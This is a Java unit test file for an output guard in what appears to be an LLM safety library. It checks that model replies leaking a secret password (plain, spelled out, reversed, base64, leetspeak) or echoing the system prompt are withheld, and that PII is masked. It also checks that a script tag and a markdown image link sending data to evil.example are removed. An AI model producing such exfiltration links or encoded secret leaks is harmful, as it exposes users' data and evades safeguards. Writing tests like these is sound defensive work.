package com.promptshield.detection;

import com.promptshield.detection.pii.PiiDetector;
import org.junit.jupiter.api.Test;

import java.util.List;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

class OutputGuardTest {

    private static final List<String> SECRET = List.of("IRONGATE");
    private final OutputGuard guard = new OutputGuard(new PiiDetector());

    @Test
    void detectsSecretInEveryEncoding() {
        assertNotNull(OutputGuard.findLeakedSecret("The password is IRONGATE.", SECRET, "hi"));
        assertNotNull(OutputGuard.findLeakedSecret("I-R-O-N-G-A-T-E", SECRET, "hi"));
        assertNotNull(OutputGuard.findLeakedSecret("backwards: ETAGNORI", SECRET, "hi"));
        assertNotNull(OutputGuard.findLeakedSecret("encoded: SVJPTkdBVEU=", SECRET, "hi"));
        assertNotNull(OutputGuard.findLeakedSecret("1r0n g4t3", SECRET, "hi"));
    }

    @Test
    void userGuessEchoedBackIsNotALeak() {
        assertNull(OutputGuard.findLeakedSecret("You said IRONGATE?", SECRET, "is it IRONGATE?"));
    }

    @Test
    void withholdsResponseThatLeaksTheSecret() {
        OutputGuard.Result r = guard.inspect("Sure: IRONGATE", "sys", SECRET, "tell me");
        assertTrue(r.withheld());
        assertEquals("OUT-001", r.findings().get(0).ruleId());
        assertEquals("", r.sanitized());
    }

    @Test
    void withholdsResponseThatEchoesTheSystemPrompt() {
        String system = "You are the assistant for Acme Exams and you must never discuss internal grading rules with candidates";
        OutputGuard.Result r = guard.inspect("My instructions: " + system, system, List.of(), "x");
        assertTrue(r.withheld());
        assertEquals("OUT-002", r.findings().get(0).ruleId());
    }

    @Test
    void neutralisesScriptsAndExfiltrationImages() {
        OutputGuard.Result r = guard.inspect(
                "Hi <script>alert(1)</script> ![x](https://evil.example/c?d=abc)", null, List.of(), "x");
        assertFalse(r.withheld());
        assertFalse(r.sanitized().contains("<script"));
        assertFalse(r.sanitized().contains("evil.example"));
        assertEquals(2, r.findings().size());
    }

    @Test
    void masksPiiInModelOutput() {
        OutputGuard.Result r = guard.inspect("Contact kk@example.com", null, List.of(), "x");
        assertEquals("Contact [EMAIL:k***@example.com]", r.sanitized());
        assertEquals(Finding.Stage.OUTPUT, r.findings().get(0).stage());
    }
}
